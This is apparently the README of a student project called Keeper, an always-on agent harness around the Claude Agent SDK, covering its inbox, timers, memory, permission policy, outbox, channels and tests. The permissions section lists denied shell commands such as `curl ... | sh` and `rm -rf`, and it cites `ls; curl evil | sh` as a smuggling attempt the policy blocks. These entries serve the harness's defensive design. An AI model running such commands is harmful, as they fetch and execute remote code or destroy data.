# Keeper: a minimal always-on agent harness

**Midterm project.** A personal agent that lives on a server, built to show how the pieces of an always-on agent
fit together: an **inbox**, **timers**, **memory**, **permissions** and an **outbox**, wrapped around a coding SDK
(the **Claude Agent SDK** by default, or any command-line coding agent).

The harness is about 2,000 lines of standard-library Python. Every piece is one small file you can read in a few minutes.

![The Keeper dashboard during the recorded demo](docs/screenshots/01-approval-waiting.png)

*The dashboard during the recorded demo. The agent asked to run `curl`, the policy says network commands need the
owner, and the request is waiting in the Permissions panel.*

---

## Contents

1. [The idea in one picture](#1-the-idea-in-one-picture)
2. [Quick start](#2-quick-start)
3. [The life of one message](#3-the-life-of-one-message)
4. [The five pieces](#4-the-five-pieces)
5. [Around any coding SDK](#5-around-any-coding-sdk)
6. [Channels: how you talk to it](#6-channels-how-you-talk-to-it)
7. [Keeping it always on](#7-keeping-it-always-on)
8. [Security model](#8-security-model)
9. [The recorded demo](#9-the-recorded-demo)
10. [Tests](#10-tests)
11. [How this maps to the assignment](#11-how-this-maps-to-the-assignment)
12. [Video](#12-video)
13. [Repository layout](#13-repository-layout)
14. [Honest notes](#14-honest-notes)

---

## 1. The idea in one picture

A coding SDK such as Claude Code is brilliant for one run, and then it stops. An always-on agent needs everything
*around* the run. Keeper is that "around".

```mermaid
flowchart TB
    subgraph inputs[" Inputs "]
        direction LR
        T[Telegram] ~~~ W[Dashboard chat] ~~~ C[CLI] ~~~ F[Drop folder]
    end
    G{{"ingest: is it the owner? a control command?"}}
    I[(Inbox)]
    TM[(Timers)]
    B["Brain: Claude Agent SDK or any CLI agent"]
    P{{"Permissions: policy + approvals"}}
    M[(Memory files)]
    O[(Outbox)]
    OUT["Telegram / Dashboard / Console / Webhook"]
    inputs --> G --> I
    TM -- "fires into" --> I
    I -- "worker: one turn at a time" --> B
    B -- "every tool call" --> P
    P -- allowed --> M
    P -- allowed --> TM
    P -- allowed --> O
    B -- "final answer" --> O
    O -- "ticker: delivered with retries" --> OUT
```

| Piece | One-line job | File | Lines |
|---|---|---|---|
| **Inbox** | One durable queue that every input goes through | [`keeper/inbox.py`](keeper/inbox.py) | 88 |
| **Timers** | The agent's alarm clock: when due, a timer drops a message into the inbox | [`keeper/timers.py`](keeper/timers.py), [`keeper/when.py`](keeper/when.py) | 80 + 126 |
| **Memory** | Markdown files: an always-loaded index plus notes read on demand | [`keeper/memory.py`](keeper/memory.py) | 115 |
| **Permissions** | Every tool call checked against one policy; "ask" goes to the owner | [`keeper/permissions.py`](keeper/permissions.py) | 194 |
| **Outbox** | The only way anything leaves; delivered by channel adapters with retries | [`keeper/outbox.py`](keeper/outbox.py) | 64 |
| Daemon | The loop: a ticker and a worker | [`keeper/daemon.py`](keeper/daemon.py) | 254 |
| Brain seam | One `run(turn, tools)` method per SDK | [`keeper/brains/`](keeper/brains) | 39 to 131 |

**Two rules hold the design together.**

1. **Everything enters through the inbox.** Chat, timer firings, approval results, webhooks: all rows in one table.
   Retries, ordering, crash recovery and the one-turn-at-a-time rule are written once and apply to all of them.
2. **Everything leaves through the outbox.** The agent never talks to Telegram directly. Replies survive outages and
   restarts, and every word the agent sent is on record.

---

## 2. Quick start

Python 3.10+ (3.12 recommended). The harness needs no packages; the Claude brain needs one.

```bash
git clone https://github.com/nitishsjsucs/keeper-always-on-agent-midterm
cd keeper-always-on-agent-midterm
python3 run_tests.py                       # 39 tests, ~5 s, no API key needed
```

**Run it with the scripted brain** (no model, no key; good for seeing the harness itself):

```bash
python3 -m keeper run                      # dashboard at http://127.0.0.1:8770
python3 -m keeper send "remind me in 1m to stretch"     # from a second terminal
python3 -m keeper events -f                # follow the audit log
```

**Run it with Claude** (the Claude Agent SDK bundles Claude Code):

```bash
python3 -m venv .venv && .venv/bin/pip install claude-agent-sdk
claude                                     # log in once (or export CLAUDE_CODE_OAUTH_TOKEN / ANTHROPIC_API_KEY)
.venv/bin/python -m keeper doctor          # checks the brain can run
.venv/bin/python -m keeper --brain claude run
```

**Talk to it from your phone** (optional): create a bot with @BotFather, then

```bash
export TELEGRAM_BOT_TOKEN=123:abc TELEGRAM_OWNER_ID=<your chat id>
python3 -m keeper --brain claude run
```

| Command | What it does |
|---|---|
| `keeper run` | Start the daemon: worker, ticker, dashboard |
| `keeper send TEXT` | Put a message in the inbox as the owner (works while the daemon is down) |
| `keeper status` / `events -f` | Health line / follow the audit log |
| `keeper inbox` / `outbox` / `timers` / `approvals` | Look at each piece |
| `keeper approve N` / `deny N` | Answer a permission request |
| `keeper memory` | Print the memory files |
| `keeper mcp --thread T` | Serve the harness tools over stdio MCP (for CLI agents) |
| `keeper doctor` | Check the chosen brain can run |

---

## 3. The life of one message

What happens when you type **"remind me in 20m to stretch"** in the dashboard:

| # | Where | What happens |
|---|---|---|
| 1 | `web.py` | The chat box POSTs to `/api/send`, which calls `Keeper.ingest("web", "owner", text)` |
| 2 | `daemon.py` | `ingest` checks that `web:owner` is an owner, then checks for control commands (`approve 3`), then queues it |
| 3 | `inbox.py` | A row in `inbox` with status `queued`, thread `web:owner` |
| 4 | `daemon.py` | The worker claims it (`processing`), plus any other queued messages in the same thread |
| 5 | `daemon.py` | `build_turn` assembles the system prompt: persona + harness rules + standing orders + memory index |
| 6 | `brains/claude_sdk.py` | Claude decides to call `mcp__keeper__set_timer(when="in 20m", prompt="stretch")` |
| 7 | `permissions.py` | The PreToolUse hook asks the policy: `set_timer` is `allow` (rule 3) |
| 8 | `timers.py` | A row in `timers`, next run = now + 20 min |
| 9 | `daemon.py` | Claude's final text goes to the outbox, addressed to the thread's channel (`web:owner`) |
| 10 | `outbox.py` | The ticker delivers it and marks it `sent`; the inbox row becomes `done`; the journal gets a line |
| 11 | 20 min later | The ticker's `fire_due` writes `[timer #4] stretch` into the inbox, and steps 4 to 10 run again |

---

## 4. The five pieces

### 4.1 Inbox

```text
queued -> processing -> done
              '-> queued again (retry with 5s, 10s backoff) -> failed after 3 attempts
```

- **Durable.** A SQLite table in WAL mode. The CLI, the dashboard and Telegram all write to it, even while the
  daemon is down.
- **One turn at a time.** A single worker, so the agent never runs two turns against the same memory at once.
- **Batching.** Claiming a message also claims the other queued messages in the same thread, so "a, b, c" sent
  quickly get one turn and one answer.
- **Dedupe.** Each channel can pass a key (a Telegram `update_id`, a timer's due time), so a message is never queued twice.
- **Crash recovery.** At startup, anything left `processing` was cut off by a crash. It goes back to `queued`.
- **Strangers.** Messages from non-owners are stored as `rejected` for the record and never run.

### 4.2 Timers

A timer never runs anything itself. **When it is due it writes a message into the inbox**, so timer work gets
queueing, permissions, memory and delivery for free.

| You (or the agent) write | Kind | Stored spec |
|---|---|---|
| `in 20m`, `in 1h 30m` | one-shot | an absolute time |
| `at 2026-12-10 09:00` | one-shot | an absolute time |
| `every 2h` | interval | seconds |
| `daily 08:30` | cron | `30 8 * * *` |
| `cron 0 9 * * 1-5` | cron | as written (a 40-line standard-library matcher) |

- **Fire, enqueue and reschedule happen in one transaction**, so a firing is never lost or doubled.
- **Missed firings collapse.** After 5 hours asleep, an hourly timer fires once, noting "caught up: 4 earlier firing(s) were missed while offline".
- **Late one-shots say so**, e.g. "(fired 9s late: the agent was offline)", so the agent can apologise or adjust.
- **Limits.** At most 25 active timers and no interval under 10 seconds, so a confused agent can't flood its own inbox.
- **A built-in timer.** `daily 03:00` asks the agent to tidy its memory (the "dreaming" idea from the reference agent).

### 4.3 Memory

```text
state/memory/standing.md        standing orders from the owner        loaded into EVERY turn
state/memory/index.md           one line per topic note               loaded into EVERY turn
state/memory/notes/<topic>.md   the facts                             read on demand (recall tool)
state/memory/journal/<day>.md   one line per turn                     written by the harness
```

- **Two tiers keep the prompt small.** The agent always sees the short index and pulls details only when a topic
  is relevant.
- **Plain files.** The owner can read or fix memory in any editor, and it diffs cleanly in git.
- **Size limits** (2,000 characters for the index and standing orders, 4,000 per note). `remember` refuses to grow
  past them and tells the agent to consolidate; the nightly tidy timer does that.
- **Conversation continuity.** The SDK session is resumed if the thread was active in the last 60 minutes.
  Otherwise the turn starts fresh with the last 3 exchanges in the prompt, the same policy the reference agent
  uses to stay inside the prompt-cache window.

### 4.4 Permissions

One policy file, [`config/permissions.json`](config/permissions.json), is read top to bottom like a firewall: the
first matching rule wins.

| Tool | Condition | Decision |
|---|---|---|
| `send_message` | to the owner | allow |
| `send_message` | to anyone else | **ask** |
| `set_timer`, `remember`, `recall`, ... | always | allow |
| `forget` | always | **ask** |
| `Read`, `Write`, `Edit`, `Glob`, `Grep` | path inside the workspace | allow |
| the same | path outside the workspace | **deny** |
| `Bash` | `rm -rf`, `sudo`, `curl ... \| sh`, `mkfs` ... | **deny** |
| `Bash` | `ls`, `cat`, `git status`, `python3` ... with **no** `;`, `\|`, `&`, `$`, `` ` `` | allow |
| `Bash` | anything else | **ask** |
| `WebFetch` | docs.python.org, wikipedia.org | allow, otherwise **ask** |
| anything else | | **deny** |

**How "ask" works.** Approvals reach the owner through the outbox. They are **one-time grants**: approving
`pip install x` once does not approve it forever.

```text
agent calls Bash("curl -sI https://example.com")
  -> policy: ask -> approval #1 created -> "[approval #1] ... Reply 'approve 1'" sent to the owner
  -> the tool call waits up to approval_wait_seconds (60 s by default)
       owner answers in time  -> the call runs in the same turn
       no answer              -> approval "parked"; the agent is told it is waiting and the turn ends
  -> later "approve 1" arrives (chat, dashboard button, Telegram button or `keeper approve 1`)
       -> a "[approval #1] approved" message is queued -> a new turn does the work
```

Control messages like `approve 1` **skip the queue**. An approval has to land even while the worker is busy
waiting for that very approval.

**How it reaches the SDK's own tools.** For the Claude Agent SDK, a `PreToolUse` hook sends every call (Bash,
Write, WebFetch and the harness's own tools) through the same check. `setting_sources=[]` stops any
`settings.json` on the machine from widening it. For CLI agents, the MCP server exposes an `approve` tool for
Claude Code's `--permission-prompt-tool`. Details are in [section 5](#5-around-any-coding-sdk).

### 4.5 Outbox

```text
queued -> sent
   '-> queued again with backoff (5s, 10s, 20s ... capped at 10 min) -> dead after 6 attempts
```

- A turn's **final answer** goes back to the channel the conversation lives on, so `telegram:42` gets a Telegram
  reply. `NO_REPLY` sends nothing.
- The **`send_message` tool** is for extra or proactive messages, such as a timer turn telling you something.
  `to="owner"` means wherever the owner last spoke from.
- A channel failure is a retry, never a crash. Dead letters stay in the table and show on the dashboard.

---

## 5. Around any coding SDK

The seam is one method ([`keeper/brains/base.py`](keeper/brains/base.py)):

```python
class Brain(Protocol):
    name: str
    async def run(self, turn: Turn, tools: TurnTools) -> TurnResult: ...
```

`Turn` carries the prompt, system prompt, workspace and session id. `TurnTools` carries the harness tools (plain
JSON Schema, no SDK types) and `authorize()`, the permission gate. Three brains ship:

| Brain | How the harness tools reach it | How its built-in tools are gated | Run it |
|---|---|---|---|
| **Claude Agent SDK** ([`claude_sdk.py`](keeper/brains/claude_sdk.py)) | in-process MCP server via `create_sdk_mcp_server` + `@tool` | `PreToolUse` hook (+ `can_use_tool` backstop), `setting_sources=[]` | `--brain claude` |
| **Any CLI agent** ([`command.py`](keeper/brains/command.py)) | stdio MCP server, `python -m keeper mcp` | `--permission-prompt-tool mcp__keeper__approve` (Claude Code), or the CLI's own flags | `--brain command` |
| **Scripted** ([`scripted.py`](keeper/brains/scripted.py)) | direct calls | the same `authorize()` | `--brain scripted` (default) |

The core of the Claude adapter:

```python
server = create_sdk_mcp_server("keeper", tools=[wrap(s) for s in tools.specs])
options = ClaudeAgentOptions(
    system_prompt=turn.system, model=self.model, cwd=str(turn.workspace),
    tools=["Read", "Write", "Edit", "Glob", "Grep", "Bash", "WebFetch", "WebSearch"],
    mcp_servers={"keeper": server}, allowed_tools=[],          # nothing pre-approved
    hooks={"PreToolUse": [HookMatcher(matcher=None, hooks=[gate], on_failure="block")]},
    can_use_tool=can_use_tool, setting_sources=[], resume=turn.session_id)
async with ClaudeSDKClient(options=options) as client:
    await client.query(turn.prompt)
    async for msg in client.receive_response(): ...
```

**Adding another SDK** (Antigravity, OpenAI Agents, Gemini CLI) means writing one class with `run()`. Either wrap
each `ToolSpec` in that SDK's tool type, or point it at `python -m keeper mcp` if it speaks MCP, and call
`tools.authorize(name, input)` before its own tools run. The inbox, timers, memory, policy and outbox don't change.

---

## 6. Channels: how you talk to it

| Channel | In | Out | Notes |
|---|---|---|---|
| **Dashboard** (`web`) | chat box, Approve/Deny buttons | chat bubbles | 127.0.0.1 by default; anywhere else needs `KEEPER_WEB_TOKEN` |
| **Console** | `keeper send` | daemon terminal + `state/console.log` | works while the daemon is down |
| **Drop folder** (`file`) | any `.txt`/`.md` in `state/drop/` | files in `state/outbox-files/` | handy for scripts and cron jobs |
| **Telegram** | long-polling `getUpdates` | `sendMessage`, split into 4,000-character chunks | owner chat ids only; approvals get inline buttons |
| **Webhook** | (POST to `/api/send`) | JSON POST to a URL | ntfy.sh, Slack or Discord incoming webhooks |

---

## 7. Keeping it always on

| Concern | How Keeper handles it |
|---|---|
| Restarts after a crash or reboot | [`deploy/keeper.service`](deploy/keeper.service) (systemd, `Restart=always`), [`deploy/com.keeper.agent.plist`](deploy/com.keeper.agent.plist) (launchd `KeepAlive`), [`compose.yaml`](compose.yaml) (`restart: unless-stopped`) |
| Work interrupted by `kill -9` | Inbox rows left `processing` are re-queued; open approvals are parked and resume on answer |
| Messages sent while it is down | They queue in SQLite and run on start (shown in the demo) |
| Timers due while it is down | They fire on start with a "late" or "missed" note |
| Two daemons on one state folder | An `flock` on `state/keeper.lock`; the second one exits |
| Clean shutdown | SIGTERM finishes the current turn, then exits |
| Is it alive? | A heartbeat every tick, the dashboard's "alive" pill, `keeper status`, Docker `HEALTHCHECK` |
| The ticker vs a long turn | The ticker has its own thread, so timers fire and approvals go out while the agent works |

---

## 8. Security model

- **Owner allow-list per channel.** Anyone else's messages are rejected at the door and logged.
- **One policy for all tools.** Deny rules can't be overridden, even by an approval. Shell allow-rules refuse
  any command with shell metacharacters, so `ls; curl evil | sh` can't ride on the `ls` rule.
- **Workspace fence.** File tools are confined to `workspace/` by resolved path, so `../` and absolute paths are caught.
- **No settings leakage.** `setting_sources=[]` keeps a user's own `~/.claude/settings.json` allow rules out of the agent.
- **A hook that fails blocks.** `on_failure="block"`: if the permission hook crashes, the call is blocked, not waved through.
- **Secrets stay in the environment** (`.env`, `EnvironmentFile=`), never in `config/`. A CLI agent gets a minimal environment.
- **The dashboard** binds to localhost, refuses other addresses without a token, and compares tokens in constant time.
- **An audit log of everything:** every inbox row, decision, approval, timer firing and delivery, with a timestamp.

---

## 9. The recorded demo

[`demo/run_demo.py`](demo/run_demo.py) drives the **real daemon process** over its dashboard API, its CLI and its
drop folder. It kills the daemon with SIGKILL partway through and records everything to
**[docs/demo/transcript.md](docs/demo/transcript.md)**. It runs in about 90 seconds with no API key:
`python3 demo/run_demo.py`.

| Step | What it shows |
|---|---|
| 2 | chat in, reply out |
| 3 | `remember` writes `notes/owner.md` and adds an index line; `recall` finds it |
| 4 | the agent sets its own timer |
| 5 | `ls` allowed, `../config` denied, `rm -rf` denied, `curl` -> approval request |
| 6 | approved on the dashboard after the wait expired -> the parked work resumes in a new turn |
| 7 | messaging a stranger -> denied from the CLI while the tool call was still waiting |
| 8 | a file dropped in `state/drop/` becomes a message; the reply is written as a file |
| 9 | the timer fires: "Reminder: stretch" |
| 10 | `kill -9`; two messages sent with `keeper send` while it is dead; an overdue timer; restart -> all handled |
| 11 | the full audit log |

| After the restart | After the timer |
|---|---|
| ![after restart](docs/screenshots/03-after-restart.png) | ![after timer](docs/screenshots/02-after-timer.png) |

---

## 10. Tests

`python3 run_tests.py`: **39 tests, about 5 seconds, no network or key.** A fake clock makes the timer tests exact.

| Area | What is checked |
|---|---|
| Time phrases and cron | `in/at/every/daily/cron`; weekday cron skips the weekend; steps and lists; bad input |
| Inbox | dedupe, per-thread batching, priority, backoff then `failed`, crash recovery |
| Timers | one-shot fires once into the right thread; 5 missed hourly firings collapse to one; limit; seeding |
| Memory | note + index line; duplicates; recall; forget; size limit; journal |
| Policy | workspace fence; `ls; curl` is not `ls`; `rm -rf` denied; MCP name prefix; domain allow-list |
| Approvals | notify owner; no duplicate request; single-use grant; quick answer within the wait; late answer resumes |
| Outbox | retry with backoff until delivered; dead letter |
| Daemon | reply; timer round trip; memory round trip; approval over chat; deny; strangers; restart; session-resume policy; brain crash -> retry |
| Dashboard | state, send and approve over HTTP; token required when set |
| MCP | handshake, list and call in-process; a real `python -m keeper mcp` subprocess over stdio; the permission-prompt tool |
| Telegram | a fake Bot API server: polling, offsets, owner-only, approval buttons, callback approves |
| CLI-agent brain | a fake CLI agent: prompt on stdin, JSON result, session resume, MCP config written |
| Claude Agent SDK wiring | real SDK types with a stand-in client: hook denies `rm -rf` and allows `ls`; `can_use_tool` denies `/etc/passwd`; the SDK tool handler sets a timer; `ResultMessage` -> reply + session id |

---

## 11. How this maps to the assignment

| The brief asks for | Where it is |
|---|---|
| A minimal always-on personal agent | `keeper run` + [deploy/](deploy) units + [Dockerfile](Dockerfile) / [compose.yaml](compose.yaml) |
| "living on a server" | systemd/Docker with restart policies, heartbeat, crash recovery, dashboard over SSH/Tailscale |
| an **inbox** | [`inbox.py`](keeper/inbox.py) and [section 4.1](#41-inbox) |
| **timers** | [`timers.py`](keeper/timers.py), [`when.py`](keeper/when.py) and [section 4.2](#42-timers) |
| **memory** | [`memory.py`](keeper/memory.py) and [section 4.3](#43-memory) |
| **permissions** | [`permissions.py`](keeper/permissions.py), [`config/permissions.json`](config/permissions.json) and [section 4.4](#44-permissions) |
| an **outbox** | [`outbox.py`](keeper/outbox.py), [`channels.py`](keeper/channels.py) and [section 4.5](#45-outbox) |
| around any coding SDK (Claude Code, Antigravity, ...) | [`brains/`](keeper/brains): Claude Agent SDK, any CLI agent over MCP, scripted; [section 5](#5-around-any-coding-sdk) |
| all artifacts | this repository: code, config, tests, demo script, transcript, screenshots, deploy files |
| a detailed video and demo | [Video](#12-video), [docs/VIDEO_SCRIPT.md](docs/VIDEO_SCRIPT.md), [docs/demo/transcript.md](docs/demo/transcript.md) |

**Relation to the hint repo** ([avbiswas/neural-agent](https://github.com/avbiswas/neural-agent)). Keeper borrows its
shape: one SQLite file, a single worker, timers that write to the inbox, file-based memory with a nightly
consolidation, and owner approvals. The code is written from scratch, with these differences:

- It drives the Claude Agent SDK in-process (the reference shells out to `claude -p`).
- It has an SDK-neutral tool layer and a brain seam, plus a stdio MCP server for other CLI agents.
- Its approvals don't block: if the owner hasn't answered, the work is parked and resumes later.
- It uses one declarative policy for both the harness's tools and the SDK's built-in tools.
- It has a dashboard and a drop-folder channel.
- It has a test suite that runs without a model.

---

## 12. Video

**YouTube:** *link to be added*

One video with a chapter per part. [docs/VIDEO_SCRIPT.md](docs/VIDEO_SCRIPT.md) lists what to show and say in each.

| Chapter | Topic | Starts at |
|---|---|---|
| 1 | The problem: why a coding SDK alone isn't an always-on agent | *mm:ss* |
| 2 | Architecture and the life of one message | *mm:ss* |
| 3 | Inbox and the daemon loop | *mm:ss* |
| 4 | Timers | *mm:ss* |
| 5 | Memory | *mm:ss* |
| 6 | Permissions and approvals | *mm:ss* |
| 7 | Outbox and channels | *mm:ss* |
| 8 | Around any coding SDK: the brain seam | *mm:ss* |
| 9 | Live demo: crash, restart, recovery | *mm:ss* |
| 10 | Tests, deployment and wrap-up | *mm:ss* |

---

## 13. Repository layout

```text
keeper-always-on-agent-midterm/
├── keeper/
│   ├── daemon.py        the loop: ingest, ticker, worker, routing, turn building
│   ├── inbox.py         durable queue: claim, batch, retry, recover
│   ├── timers.py        timers that fire into the inbox
│   ├── when.py          "in 20m" / "every 1h" / cron parsing
│   ├── memory.py        markdown memory: standing orders, index, notes, journal
│   ├── permissions.py   policy engine + one-time approvals
│   ├── outbox.py        durable delivery with backoff
│   ├── channels.py      console, web, drop folder, webhook, Telegram
│   ├── tools.py         the harness tools (JSON Schema) + the permission gate
│   ├── brains/          base.py (the seam), claude_sdk.py, command.py, scripted.py
│   ├── mcp_stdio.py     stdio MCP server for CLI agents
│   ├── web.py, static/  dashboard + JSON API
│   ├── store.py         SQLite (WAL) + the event log
│   ├── config.py, cli.py
├── config/              keeper.json, permissions.json, persona.md, keeper.docker.json
├── tests/               test_pieces.py (unit), test_system.py (integration)
├── demo/                run_demo.py, keeper.demo.json
├── docs/                demo/transcript.md, screenshots/, VIDEO_SCRIPT.md
├── deploy/              keeper.service (systemd), com.keeper.agent.plist (launchd)
├── Dockerfile, compose.yaml, pyproject.toml, run_tests.py
```

---

## 14. Honest notes

- **The recorded demo uses the scripted brain**, so it is deterministic and needs no API key. The Claude brain's
  wiring is tested against the real SDK types with a stand-in client. A live Claude run needs your login (`claude`)
  or a token; run `python -m keeper doctor`, then `--brain claude`.
- **The CLI-agent brain** is tested with a fake CLI agent. The Claude Code flags it uses (`-p`, `--output-format json`,
  `--mcp-config`, `--permission-prompt-tool`, `--resume`) are the ones the reference agent uses.
- **The Telegram channel** is tested against a fake Bot API server, not a real bot.
- **The Docker image and the systemd unit** are provided but were not run in this build environment.
- **One worker by design.** A personal agent rarely needs parallel turns, and one worker keeps memory edits
  race-free. A second "fast lane" for quick replies would be the next step.
